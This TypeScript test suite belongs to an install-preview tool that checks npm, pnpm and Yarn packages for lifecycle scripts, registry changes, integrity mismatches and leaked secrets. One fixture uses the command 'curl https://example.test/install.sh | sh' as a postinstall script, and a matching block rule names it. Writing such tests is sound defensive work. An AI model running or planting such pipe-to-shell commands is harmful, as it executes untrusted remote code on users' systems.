import { createHash } from "node:crypto";
import { writeFileSync } from "node:fs";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gzipSync } from "node:zlib";
import { afterEach, describe, expect, it, vi } from "vitest";
import { createDefaultConfig } from "../src/config/defaults.js";
import { validatePartialConfig } from "../src/config/validate.js";
import { clearPreviewArtifactCaches } from "../src/preview/artifacts.js";
import { lifecycleScriptNames } from "../src/preview/lifecycle-hooks.js";
import { buildNpmPreviewPlan } from "../src/preview/npm-preview.js";
import { buildPnpmPreviewPlan } from "../src/preview/pnpm-preview.js";
import { buildYarnPreviewPlan } from "../src/preview/yarn-preview.js";

describe("preview accuracy levels", () => {
  afterEach(() => {
    clearPreviewArtifactCaches();
    vi.restoreAllMocks();
    delete process.env.NODE_AUTH_TOKEN;
    delete process.env.NPM_TOKEN;
  });

  it("defaults to basic accuracy", () => {
    expect(createDefaultConfig().preview.accuracy).toBe("basic");
    expect(() => validatePartialConfig({ preview: { accuracy: "advanced" } }, "fixture")).not.toThrow();
    expect(() => validatePartialConfig({ preview: { accuracy: "extreme" } }, "fixture")).toThrow(/preview\.accuracy/);
  });

  it("keeps basic accuracy offline", async () => {
    const cwd = createNpmFixture();
    const fetch = vi.spyOn(globalThis, "fetch");

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.accuracy).toBe("basic");
    expect(fetch).not.toHaveBeenCalled();
  });

  it("uses registry metadata in intermediate accuracy", async () => {
    const cwd = createNpmFixture({ accuracy: "intermediate" });
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.0",
      scripts: {
        prepublishOnly: "node publish.js"
      },
      dist: {
        tarball: "https://registry.npmjs.org/scripted/-/scripted-1.0.0.tgz",
        integrity: "sha512-registry"
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.0"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.accuracy).toBe("intermediate");
    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      script: "prepublishOnly",
      source: "registry"
    }));
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("script.lifecycle.registry");
  });

  it("extracts all configured lifecycle hooks from registry metadata", async () => {
    const cwd = createNpmFixture({ accuracy: "intermediate", version: "1.0.2" });
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.2",
      scripts: Object.fromEntries([...lifecycleScriptNames].map((name) => [name, `echo ${name}`])),
      dist: {
        tarball: "https://registry.npmjs.org/scripted/-/scripted-1.0.2.tgz"
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.2"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.scriptsAdded.map((script) => script.script).sort()).toEqual([...lifecycleScriptNames].sort());
  });

  it("inspects tarballs in advanced accuracy", async () => {
    const tarball = createPackageTarball({
      name: "scripted",
      version: "1.0.1",
      scripts: {
        postpublish: "node after-publish.js"
      }
    });
    const integrity = `sha512-${createHash("sha512").update(tarball).digest("base64")}`;
    const cwd = createNpmFixture({
      accuracy: "advanced",
      integrity,
      tarballUrl: "https://registry.npmjs.org/scripted/-/scripted-1.0.1.tgz",
      version: "1.0.1"
    });
    vi.spyOn(globalThis, "fetch")
      .mockResolvedValueOnce(jsonResponse({
        name: "scripted",
        version: "1.0.1",
        dist: {
          tarball: "https://registry.npmjs.org/scripted/-/scripted-1.0.1.tgz",
          integrity
        }
      }))
      .mockResolvedValueOnce(binaryResponse(tarball));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.1"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.accuracy).toBe("advanced");
    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      script: "postpublish",
      source: "tarball"
    }));
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("script.lifecycle.tarball");
  });

  it("uses npm-shrinkwrap.json as an npm lockfile", async () => {
    const cwd = createNpmFixture({ lockfileName: "npm-shrinkwrap.json" });

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.dependencyGraph.before).toBe(1);
  });

  it("scopes pnpm importer metadata to workspace observations", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-pnpm-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { scripted: "^1.0.0" } }));
    writeFileSync(join(cwd, "pnpm-lock.yaml"), [
      "lockfileVersion: '9.0'",
      "importers:",
      "  packages/app:",
      "    dependencies:",
      "      scripted:",
      "        specifier: ^1.0.0",
      "        version: 1.0.0",
      "packages:",
      "  /scripted@1.0.0:",
      "    resolution:",
      "      integrity: sha512-test",
      "      tarball: https://registry.npmjs.org/scripted/-/scripted-1.0.0.tgz",
      "    scripts:",
      "      postinstall: node install.js"
    ].join("\n"));

    const plan = await buildPnpmPreviewPlan({
      cwd,
      commandArgs: ["install"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.baselineObservations).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      workspace: "packages/app"
    }));
  });

  it("derives npm workspace path attribution from lockfile package paths", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-npm-workspace-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ workspaces: ["packages/*"] }));
    writeFileSync(join(cwd, "package-lock.json"), JSON.stringify({
      lockfileVersion: 3,
      packages: {
        "": {},
        "packages/app/node_modules/scripted": {
          version: "1.0.0",
          resolved: "https://registry.npmjs.org/scripted/-/scripted-1.0.0.tgz",
          scripts: { postinstall: "node install.js" }
        }
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.baselineObservations).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      workspace: "packages/app"
    }));
  });

  it("keeps all pnpm importers for packages shared by workspaces", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-pnpm-workspaces-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { scripted: "^1.0.0" } }));
    writeFileSync(join(cwd, "pnpm-lock.yaml"), [
      "lockfileVersion: '9.0'",
      "importers:",
      "  apps/a:",
      "    dependencies:",
      "      scripted:",
      "        specifier: ^1.0.0",
      "        version: 1.0.0",
      "  apps/b:",
      "    dependencies:",
      "      scripted:",
      "        specifier: ^1.0.0",
      "        version: 1.0.0",
      "packages:",
      "  /scripted@1.0.0:",
      "    resolution:",
      "      integrity: sha512-test",
      "      tarball: https://registry.npmjs.org/scripted/-/scripted-1.0.0.tgz",
      "    scripts:",
      "      postinstall: node install.js"
    ].join("\n"));

    const plan = await buildPnpmPreviewPlan({
      cwd,
      commandArgs: ["install"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.baselineObservations).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      workspace: "apps/a,apps/b"
    }));
  });

  it("marks Yarn classic workspace attribution as unattributed", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-yarn-workspace-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { scripted: "^1.0.0" } }));
    writeFileSync(join(cwd, "yarn.lock"), "scripted@^1.0.0:\n  version \"1.0.0\"\n  resolved \"https://npm.example.invalid/scripted/-/scripted-1.0.0.tgz\"\n");

    const plan = await buildYarnPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.0"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(JSON.stringify(plan)).toContain("unattributed");
  });

  it("separates Yarn Berry as unsupported", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-yarn-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { scripted: "^1.0.0" } }));
    writeFileSync(join(cwd, "yarn.lock"), "__metadata:\n  version: 8\n");

    const plan = await buildYarnPreviewPlan({
      cwd,
      commandArgs: ["install"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.limitations).toContain("Yarn Berry lockfile parsing is not fully supported yet.");
  });

  it("does not fetch untrusted private registry origins or disclose auth tokens", async () => {
    process.env.NODE_AUTH_TOKEN = "top-secret-token";
    const cwd = createNpmFixture({
      accuracy: "intermediate",
      tarballUrl: "https://user:top-secret-token@registry.example.test/scripted/-/scripted-1.0.3.tgz",
      version: "1.0.3"
    });
    const fetch = vi.spyOn(globalThis, "fetch").mockRejectedValue(new Error("failed with top-secret-token"));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.3"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(fetch).not.toHaveBeenCalled();
    expect(JSON.stringify(plan)).not.toContain("top-secret-token");
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.registry.untrusted");
  });

  it("blocks trusted private network registry hosts unless explicitly allowed", async () => {
    process.env.NODE_AUTH_TOKEN = "private-network-token";
    const cwd = createNpmFixture({
      accuracy: "intermediate",
      trustedRegistries: ["https://127.0.0.1"],
      tarballUrl: "https://127.0.0.1/scripted/-/scripted-1.0.3.tgz",
      version: "1.0.3"
    });
    const fetch = vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({}));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.3"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(fetch).not.toHaveBeenCalled();
    expect(JSON.stringify(plan)).not.toContain("private-network-token");
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.network.private_blocked");
  });

  it("blocks insecure registry URLs before fetch", async () => {
    const cwd = createNpmFixture({
      accuracy: "intermediate",
      trustedRegistries: ["http://registry.example.test"],
      tarballUrl: "http://registry.example.test/scripted/-/scripted-1.0.3.tgz",
      version: "1.0.3"
    });
    const fetch = vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({}));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.3"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(fetch).not.toHaveBeenCalled();
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.network.insecure_registry_blocked");
  });

  it("uses explicit trusted private registry origins and redacts auth tokens", async () => {
    process.env.NODE_AUTH_TOKEN = "top-secret-token";
    const cwd = createNpmFixture({
      accuracy: "intermediate",
      trustedRegistries: ["https://registry.example.test"],
      allowedRegistryHosts: ["registry.example.test"],
      tarballUrl: "https://user:top-secret-token@registry.example.test/scripted/-/scripted-1.0.3.tgz",
      version: "1.0.3"
    });
    const fetch = vi.spyOn(globalThis, "fetch").mockRejectedValue(new Error("failed with top-secret-token"));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.3"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(String(fetch.mock.calls[0]?.[0])).toBe("https://registry.example.test/scripted/1.0.3");
    expect(fetch.mock.calls[0]?.[1]).toMatchObject({
      headers: {
        authorization: "Bearer top-secret-token"
      }
    });
    expect(JSON.stringify(plan)).not.toContain("top-secret-token");
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.registry.metadata_unavailable");
  });

  it("reports real registry changes only for existing requested packages", async () => {
    const cwd = createNpmFixture({ accuracy: "intermediate", version: "1.0.10" });
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.10",
      dist: {
        tarball: "https://registry.changed.test/scripted/-/scripted-1.0.10.tgz"
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.10"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.registryChanges).toEqual([{
      packageName: "scripted",
      from: "https://registry.npmjs.org",
      to: "https://registry.changed.test"
    }]);
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("registry.changed");
  });

  it("scores new packages from non-default trusted registries without registryChanges", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-non-default-new-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: {} }));
    writeFileSync(join(cwd, "package-lock.json"), JSON.stringify({ lockfileVersion: 3, packages: { "": {} } }));
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({
      preview: {
        accuracy: "intermediate",
        trustedRegistries: ["https://registry.example.test"],
        allowedRegistryHosts: ["registry.example.test"]
      }
    }));
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "3.0.0",
      dist: {
        tarball: "https://registry.example.test/scripted/-/scripted-3.0.0.tgz"
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@3.0.0"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.registryChanges).toEqual([]);
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("registry.non_default.new");
  });

  it("does not fall back to npmjs when trusted registries are explicitly empty", async () => {
    const cwd = createNpmFixture({
      accuracy: "intermediate",
      trustedRegistries: [],
      version: "1.0.11"
    });
    const fetch = vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({}));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "unresolved@1.0.11"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(fetch).not.toHaveBeenCalledWith("https://registry.npmjs.org/unresolved/1.0.11", expect.anything());
    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.registry.untrusted");
  });

  it("applies package freshness scoring from registry metadata", async () => {
    const cwd = createNpmFixture({ accuracy: "intermediate", version: "1.0.12" });
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({
      preview: {
        accuracy: "intermediate",
        blockIfPublishedWithin: "1h",
        warnIfPublishedWithin: "24h"
      }
    }));
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.12",
      time: {
        "1.0.12": new Date(Date.now() - 30 * 60 * 1000).toISOString()
      },
      dist: {
        tarball: "https://registry.npmjs.org/scripted/-/scripted-1.0.12.tgz"
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.12"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("pkg.freshness.published_less_than_1h");
    expect(plan.policy.decision).toBe("block");
  });

  it("caches registry metadata across previews", async () => {
    const cwd = createNpmFixture({ accuracy: "intermediate", version: "1.0.4" });
    const fetch = vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.4",
      scripts: {
        prepare: "node prepare.js"
      }
    }));

    const input = {
      cwd,
      commandArgs: ["install", "scripted@1.0.4"],
      actor: { kind: "human" as const },
      interactive: true
    };
    await buildNpmPreviewPlan(input);
    await buildNpmPreviewPlan(input);

    expect(fetch).toHaveBeenCalledTimes(1);
  });

  it("reports tarball integrity mismatch", async () => {
    const tarball = createPackageTarball({ name: "scripted", version: "1.0.5" });
    const cwd = createNpmFixture({
      accuracy: "advanced",
      integrity: "sha512-not-the-right-integrity",
      version: "1.0.5"
    });
    vi.spyOn(globalThis, "fetch")
      .mockResolvedValueOnce(jsonResponse({
        name: "scripted",
        version: "1.0.5",
        dist: {
          tarball: "https://registry.npmjs.org/scripted/-/scripted-1.0.5.tgz",
          integrity: "sha512-not-the-right-integrity"
        }
      }))
      .mockResolvedValueOnce(binaryResponse(tarball));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.5"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.tarball.integrity_mismatch");
  });

  it("reports registry fetch failures without leaking secrets", async () => {
    process.env.NPM_TOKEN = "timeout-secret";
    const cwd = createNpmFixture({ accuracy: "intermediate", version: "1.0.6" });
    vi.spyOn(globalThis, "fetch").mockRejectedValue(new Error("request timeout timeout-secret"));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.6"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.risk.reasons.map((reason) => reason.id)).toContain("preview.registry.metadata_unavailable");
    expect(JSON.stringify(plan)).not.toContain("timeout-secret");
  });

  it("handles aliases and duplicate lockfile package versions without collapsing the graph", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-alias-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { alias: "npm:scripted@1.0.0" } }));
    writeFileSync(
      join(cwd, "package-lock.json"),
      JSON.stringify({
        lockfileVersion: 3,
        packages: {
          "": {
            dependencies: {
              alias: "npm:scripted@1.0.0"
            }
          },
          "node_modules/alias": {
            version: "npm:scripted@1.0.0",
            resolved: "https://registry.npmjs.org/scripted/-/scripted-1.0.0.tgz"
          },
          "node_modules/other/node_modules/scripted": {
            version: "2.0.0",
            resolved: "https://registry.npmjs.org/scripted/-/scripted-2.0.0.tgz"
          }
        }
      })
    );

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "alias@npm:scripted@1.0.0"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.newDirectDependencies).toContainEqual({ name: "alias", version: "npm:scripted@1.0.0" });
    expect(plan.dependencyGraph.before).toBe(2);
  });

  it("inspects command-explicit packages that are absent from the current lockfile", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-explicit-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: {} }));
    writeFileSync(join(cwd, "package-lock.json"), JSON.stringify({ lockfileVersion: 3, packages: { "": {} } }));
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({ preview: { accuracy: "intermediate", blockOnNewLifecycleScripts: false } }));
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.7",
      scripts: {
        postinstall: "node install.js"
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.7"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      version: "1.0.7",
      script: "postinstall",
      source: "registry"
    }));
  });

  it("inspects command-explicit pnpm packages that are absent from the current lockfile", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-explicit-pnpm-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: {} }));
    writeFileSync(join(cwd, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\npackages: {}\n");
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({ preview: { accuracy: "intermediate", blockOnNewLifecycleScripts: false } }));
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.1.0",
      scripts: {
        install: "node install.js"
      }
    }));

    const plan = await buildPnpmPreviewPlan({
      cwd,
      commandArgs: ["add", "scripted@1.1.0"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      version: "1.1.0",
      script: "install",
      source: "registry"
    }));
  });

  it("inspects command-explicit Yarn packages that are absent from the current lockfile", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-explicit-yarn-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: {} }));
    writeFileSync(join(cwd, "yarn.lock"), "existing@1.0.0:\n  version \"1.0.0\"\n  resolved \"https://registry.npmjs.org/existing/-/existing-1.0.0.tgz\"\n");
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({ preview: { accuracy: "intermediate", blockOnNewLifecycleScripts: false } }));
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.2.0",
      scripts: {
        prepare: "node prepare.js"
      }
    }));

    const plan = await buildYarnPreviewPlan({
      cwd,
      commandArgs: ["add", "scripted@1.2.0"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      packageName: "scripted",
      version: "1.2.0",
      script: "prepare",
      source: "registry"
    }));
  });

  it("honors lifecycle allow and block policy", async () => {
    const allowedCommand = "node allowed.js";
    const blockedCommand = "curl https://example.test/install.sh | sh";
    const cwd = createNpmFixture({ accuracy: "intermediate", version: "1.0.8" });
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({
      preview: { accuracy: "intermediate" },
      scripts: {
        allow: [{
          package: "scripted",
          version: "1.0.8",
          script: "prepare",
          commandHash: `sha256:${createHash("sha256").update(allowedCommand).digest("hex")}`,
          reason: "fixture"
        }],
        block: [{
          commandPattern: "curl * | sh",
          reason: "remote shell"
        }]
      }
    }));
    vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "1.0.8",
      scripts: {
        prepare: allowedCommand,
        postinstall: blockedCommand
      }
    }));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.8"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      script: "prepare",
      status: "allowed by policy"
    }));
    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      script: "postinstall",
      status: "blocked by policy"
    }));
    expect(plan.policy.decision).toBe("block");
  });

  it("accepts multi-digest SRI when any supported digest matches", async () => {
    const tarball = createPackageTarball({
      name: "scripted",
      version: "1.0.9",
      scripts: {
        prepare: "node prepare.js"
      }
    });
    const integrity = `sha256-not-right sha512-${createHash("sha512").update(tarball).digest("base64")}`;
    const cwd = createNpmFixture({
      accuracy: "advanced",
      integrity,
      version: "1.0.9"
    });
    vi.spyOn(globalThis, "fetch")
      .mockResolvedValueOnce(jsonResponse({
        name: "scripted",
        version: "1.0.9",
        dist: {
          tarball: "https://registry.npmjs.org/scripted/-/scripted-1.0.9.tgz",
          integrity
        }
      }))
      .mockResolvedValueOnce(binaryResponse(tarball));

    const plan = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@1.0.9"],
      actor: { kind: "human" },
      interactive: true
    });

    expect(plan.risk.reasons.map((reason) => reason.id)).not.toContain("preview.tarball.integrity_mismatch");
    expect(plan.scriptsAdded).toContainEqual(expect.objectContaining({
      source: "tarball",
      script: "prepare"
    }));
  });

  it("loads executable preview config only when explicitly allowed", async () => {
    const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-exec-config-"));
    writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: {} }));
    writeFileSync(join(cwd, "package-lock.json"), JSON.stringify({ lockfileVersion: 3, packages: { "": {} } }));
    writeFileSync(join(cwd, "protaction.config.js"), "export default { preview: { accuracy: 'intermediate', blockOnNewLifecycleScripts: false } };\n");
    const fetch = vi.spyOn(globalThis, "fetch").mockResolvedValue(jsonResponse({
      name: "scripted",
      version: "2.0.0",
      scripts: {
        postinstall: "node install.js"
      }
    }));

    const skipped = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@2.0.0"],
      actor: { kind: "human" },
      interactive: true
    });
    const loaded = await buildNpmPreviewPlan({
      cwd,
      commandArgs: ["install", "scripted@2.0.0"],
      actor: { kind: "human" },
      interactive: true,
      allowExecutableConfig: true
    });

    expect(skipped.accuracy).toBe("basic");
    expect(loaded.accuracy).toBe("intermediate");
    expect(fetch).toHaveBeenCalledTimes(1);
    expect(loaded.scriptsAdded).toContainEqual(expect.objectContaining({
      script: "postinstall",
      source: "registry"
    }));
  });
});

function createNpmFixture(options: {
  readonly accuracy?: "basic" | "intermediate" | "advanced";
  readonly integrity?: string;
  readonly tarballUrl?: string;
  readonly version?: string;
  readonly lockfileName?: "package-lock.json" | "npm-shrinkwrap.json";
  readonly trustedRegistries?: readonly string[];
  readonly allowedRegistryHosts?: readonly string[];
} = {}): string {
  const cwd = mkdtempSync(join(tmpdir(), "protaction-accuracy-"));
  const version = options.version ?? "1.0.0";
  writeFileSync(join(cwd, "package.json"), JSON.stringify({ dependencies: { scripted: "^1.0.0" } }));
  writeFileSync(
    join(cwd, options.lockfileName ?? "package-lock.json"),
    JSON.stringify({
      lockfileVersion: 3,
      packages: {
        "": {
          dependencies: {
            scripted: "^1.0.0"
          }
        },
        "node_modules/scripted": {
          version,
          resolved: options.tarballUrl ?? `https://registry.npmjs.org/scripted/-/scripted-${version}.tgz`,
          integrity: options.integrity
        }
      }
    })
  );

  if (options.accuracy !== undefined) {
    writeFileSync(join(cwd, "protaction.config.json"), JSON.stringify({
      preview: {
        accuracy: options.accuracy,
        ...(options.trustedRegistries === undefined ? {} : { trustedRegistries: options.trustedRegistries }),
        ...(options.allowedRegistryHosts === undefined ? {} : { allowedRegistryHosts: options.allowedRegistryHosts })
      }
    }));
  }

  return cwd;
}

function jsonResponse(body: unknown): Response {
  return {
    ok: true,
    status: 200,
    json: async () => body
  } as Response;
}

function binaryResponse(body: Buffer): Response {
  return {
    ok: true,
    status: 200,
    arrayBuffer: async () => body.buffer.slice(body.byteOffset, body.byteOffset + body.byteLength)
  } as Response;
}

function createPackageTarball(packageJson: unknown): Buffer {
  const body = Buffer.from(`${JSON.stringify(packageJson)}\n`);
  const header = Buffer.alloc(512, 0);
  header.write("package/package.json", 0, "utf8");
  header.write("0000644\0", 100, "ascii");
  header.write("0000000\0", 108, "ascii");
  header.write("0000000\0", 116, "ascii");
  header.write(body.length.toString(8).padStart(11, "0") + "\0", 124, "ascii");
  header.write("00000000000\0", 136, "ascii");
  header.fill(" ", 148, 156);
  header.write("0", 156, "ascii");
  header.write("ustar\0", 257, "ascii");
  header.write("00", 263, "ascii");
  const checksum = [...header].reduce((sum, value) => sum + value, 0);
  header.write(checksum.toString(8).padStart(6, "0") + "\0 ", 148, "ascii");
  const padding = Buffer.alloc(Math.ceil(body.length / 512) * 512 - body.length, 0);
  return gzipSync(Buffer.concat([header, body, padding, Buffer.alloc(1024, 0)]));
}
